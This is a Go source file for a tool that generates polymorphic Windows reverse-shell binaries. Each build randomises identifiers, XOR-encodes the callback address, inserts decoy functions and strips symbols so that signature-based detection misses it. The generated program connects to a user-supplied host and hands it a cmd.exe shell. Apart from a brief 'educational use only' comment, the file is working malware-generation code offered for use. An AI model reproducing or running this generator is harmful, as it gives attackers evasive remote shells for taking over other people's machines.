// Command polymorph generates a fresh reverse-shell binary every time it is
// run. Each generated binary keeps the same behaviour but has different
// identifiers, constants, string encoding and control-flow decorations, so
// its bytes and hash change from one build to the next.
//
// Educational use only. Test inside an isolated virtual machine against a
// listener you control.
package main

import (
	"flag"
	"fmt"
	mathrand "math/rand"
	"os"
	"os/exec"
	"path/filepath"
	"strconv"
	"strings"
	"time"
)

func main() {
	fs := flag.NewFlagSet("polymorph", flag.ExitOnError)
	generate := fs.String("generate", "", "Generate a polymorphic binary.")
	payload := fs.String("payload", "127.0.0.1:4444", "Reverse shell payload (host:port).")

	fs.Usage = func() {
		fmt.Fprintln(os.Stderr, "Polymorphic Program Usage:")
		fs.PrintDefaults()
	}
	_ = fs.Parse(os.Args[1:])

	if *generate == "" {
		fs.Usage()
		os.Exit(2)
	}

	address := strings.TrimSpace(*payload)
	if address == "" {
		address = "127.0.0.1:4444"
	}
	if !strings.Contains(address, ":") {
		address += ":4444"
	}

	goos := "windows"

	outPath, err := filepath.Abs(*generate)
	if err != nil {
		fmt.Fprintf(os.Stderr, "[ERROR] output path: %v\n", err)
		os.Exit(1)
	}
	if err := os.MkdirAll(filepath.Dir(outPath), 0o755); err != nil {
		fmt.Fprintf(os.Stderr, "[ERROR] output directory: %v\n", err)
		os.Exit(1)
	}

	source := buildSource(address, goos)
	if err := compile(source, outPath, goos); err != nil {
		fmt.Fprintf(os.Stderr, "[ERROR] %v\n", err)
		os.Exit(1)
	}

	fmt.Printf("Polymorphic binary generated successfully as %q.\n", *generate)
}

// buildSource creates a complete Go program with randomised structure.
func buildSource(address, goos string) string {
	r := mathrand.New(mathrand.NewSource(time.Now().UnixNano()))

	key := byte(1 + r.Intn(255))
	encoded := make([]byte, len(address))
	for i := 0; i < len(address); i++ {
		encoded[i] = address[i] ^ key
	}

	var byteList strings.Builder
	for i, b := range encoded {
		if i > 0 {
			byteList.WriteString(", ")
		}
		byteList.WriteString(strconv.Itoa(int(b)))
	}

	shell := "cmd.exe"

	decodeName := ident(r, "decode")
	var b strings.Builder
	b.WriteString("package main\n\n")
	b.WriteString("import (\n\t\"fmt\"\n\t\"net\"\n\t\"os/exec\"\n)\n\n")

	// A variable number of decoy functions changes the layout between builds.
	decoyCount := 1 + r.Intn(3)
	decoys := make([]string, 0, decoyCount)
	for i := 0; i < decoyCount; i++ {
		name := ident(r, "calc")
		decoys = append(decoys, name)
		fmt.Fprintf(&b, "func %s() int {\n\treturn %d*%d + %d\n}\n\n",
			name, r.Intn(100000), r.Intn(1000), r.Intn(100000))
	}

	fmt.Fprintf(&b, "func %s(data []byte, k byte) string {\n", decodeName)
	b.WriteString("\tout := make([]byte, len(data))\n")
	b.WriteString("\tfor i := range data {\n\t\tout[i] = data[i] ^ k\n\t}\n")
	b.WriteString("\treturn string(out)\n}\n\n")

	b.WriteString("func main() {\n")
	b.WriteString("\tfmt.Println(\"[INFO] Polymorphic signature updated successfully.\")\n")
	fmt.Fprintf(&b, "\taddr := %s([]byte{%s}, byte(%d))\n", decodeName, byteList.String(), key)
	b.WriteString("\tfmt.Println(\"[INFO] Reverse shell initialized. Attempting connection to attacker...\")\n")
	b.WriteString("\tconn, err := net.Dial(\"tcp\", addr)\n")
	b.WriteString("\tif err != nil {\n\t\treturn\n\t}\n")
	b.WriteString("\tdefer conn.Close()\n")
	fmt.Fprintf(&b, "\tsh := exec.Command(%q)\n", shell)
	b.WriteString("\tsh.Stdin = conn\n\tsh.Stdout = conn\n\tsh.Stderr = conn\n")
	b.WriteString("\t_ = sh.Run()\n")
	for _, name := range decoys {
		fmt.Fprintf(&b, "\t_ = %s()\n", name)
	}
	b.WriteString("}\n")

	return b.String()
}

// compile builds the generated source into outPath in a temporary module.
func compile(source, outPath, goos string) error {
	dir, err := os.MkdirTemp("", "hb-poly-*")
	if err != nil {
		return err
	}
	defer os.RemoveAll(dir)

	if err := os.WriteFile(filepath.Join(dir, "go.mod"), []byte("module polygen\n\ngo 1.21\n"), 0o644); err != nil {
		return err
	}
	if err := os.WriteFile(filepath.Join(dir, "main.go"), []byte(source), 0o644); err != nil {
		return err
	}

	args := []string{"build", "-trimpath", "-ldflags", "-s -w", "-o", outPath, "."}
	cmd := exec.Command("go", args...)
	cmd.Dir = dir
	cmd.Env = append(os.Environ(),
		"GOOS="+goos,
		"GOARCH=amd64",
		"CGO_ENABLED=0",
		"GO111MODULE=on",
	)
	output, err := cmd.CombinedOutput()
	if err != nil {
		return fmt.Errorf("go build failed: %v\n%s", err, output)
	}
	return nil
}

// ident returns a random, valid and non-keyword Go identifier.
func ident(r *mathrand.Rand, prefix string) string {
	const letters = "abcdefghijklmnopqrstuvwxyz"
	var b strings.Builder
	b.WriteString(prefix)
	for i := 0; i < 8; i++ {
		b.WriteByte(letters[r.Intn(len(letters))])
	}
	return b.String()
}
